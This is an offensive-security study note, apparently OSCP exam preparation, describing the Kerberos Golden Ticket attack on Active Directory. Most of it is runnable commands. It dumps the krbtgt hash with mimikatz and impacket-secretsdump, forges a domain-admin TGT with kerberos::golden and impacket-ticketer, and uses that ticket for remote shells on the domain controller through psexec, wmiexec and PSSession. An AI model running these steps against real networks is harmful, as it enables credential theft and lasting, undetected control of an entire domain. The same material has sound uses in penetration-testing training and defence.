# Golden Ticket

## When

You have the **`krbtgt` NTLM hash** and the domain SID. That means Domain Admin, or full control of the DC.

## Goal

Forge a TGT for any user, with any group membership, and use it to access any resource in the domain.

## How it works

Every TGT is encrypted and signed with the **`krbtgt` password hash**, a secret known only to the KDCs. With that hash you can build a TGT yourself: the DC cannot tell it from a real one.

```text
krbtgt hash  →  forge a TGT  →  the KDC issues TGS for anything you ask
```

> The ticket is valid for 10 years by default. It survives password changes of the account you impersonate, but **not** a change of the `krbtgt` password.

### What you need

```text
1. krbtgt NTLM hash
2. Domain SID
3. Domain name (FQDN)
```

> The domain SID is the same one used for Silver Tickets: `whoami /user` minus the RID, or `Get-DomainSID`.

## Get the hash

```powershell
.\mimikatz.exe
lsadump::lsa /patch
```

> Dumps the LSA secrets, including `krbtgt`. Needs Domain Admin or SYSTEM on the DC.

```shell
impacket-secretsdump -just-dc-user krbtgt <domain>/<admin>:'<pass>'@<dc-ip>
```

> Same from Kali, with DCSync. See [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync|DCSync]].

```text
Domain : CORP / S-1-5-21-1987370270-658905905-1781884369
krbtgt : 1693c6cefafffc7af11ef34d1c788f47
```

> The SID is the domain SID, without the RID. The hash is the NTLM hash of `krbtgt`.

## Forge the ticket

### Mimikatz (from a Windows host)

```powershell
.\mimikatz.exe
kerberos::purge
kerberos::golden /user:<user> /domain:<domain> /sid:<domain-sid> /krbtgt:<krbtgt-ntlm> /ptt
```

> `kerberos::purge` clears the tickets already in memory, so the forged one is the only one used. `/ptt` injects it immediately.

```text
kerberos::golden /user:Administrator /domain:corp.com /sid:S-1-5-21-... /krbtgt:<hash> /ptt /id:500 /groups:512,513,518,519,520
```

> `/id:500` sets the RID to Administrator, `/groups` sets the group memberships written in the ticket. Defaults already include Domain Admins.

```powershell
klist
```

> Confirms the ticket is in memory. Look for `Server: krbtgt`.

### Impacket (from Kali)

```shell
impacket-ticketer -nthash <krbtgt-ntlm> -domain-sid <domain-sid> -domain <domain> <user>
```

> Writes `<user>.ccache` in the current directory.

```shell
export KRB5CCNAME=<user>.ccache
impacket-psexec -k -no-pass <domain>/<user>@<dc>.<domain>
```

> `-k -no-pass` reads the ticket from `KRB5CCNAME`. Use the **hostname**: with an IP, Impacket falls back to NTLM and the ticket is ignored.

## Use it

```powershell
.\PsExec.exe \\<dc>.<domain> cmd.exe
```

```powershell
Enter-PSSession -ComputerName <dc>.<domain>
```

```shell
impacket-wmiexec -k -no-pass <domain>/<user>@<dc>.<domain>
```

> Always the **hostname**, never the IP. With an IP, Windows uses NTLM and the forged ticket is never presented.

## Limits

```text
krbtgt password changed twice   → all golden tickets invalid
Ticket lifetime                 → 10 years by default
Works from any machine          → even one not joined to the domain
Does not need the DC            → only the hash and the SID
```

> **Do not change the `krbtgt` password twice.** It breaks replication between DCs and is a destructive change: the exam rules forbid it.

## Next

| Finding | Go to |
| --- | --- |
| Domain access | dump the DC, read `proof.txt` |
| Need a service ticket only | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Silver Ticket\|Silver Ticket]] |
| Need the hash | [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync\|DCSync]] |
| Have a real TGT instead | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync|DCSync]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Silver Ticket|Silver Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Tools/Mimikatz|Mimikatz]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory|Notes Theory]]
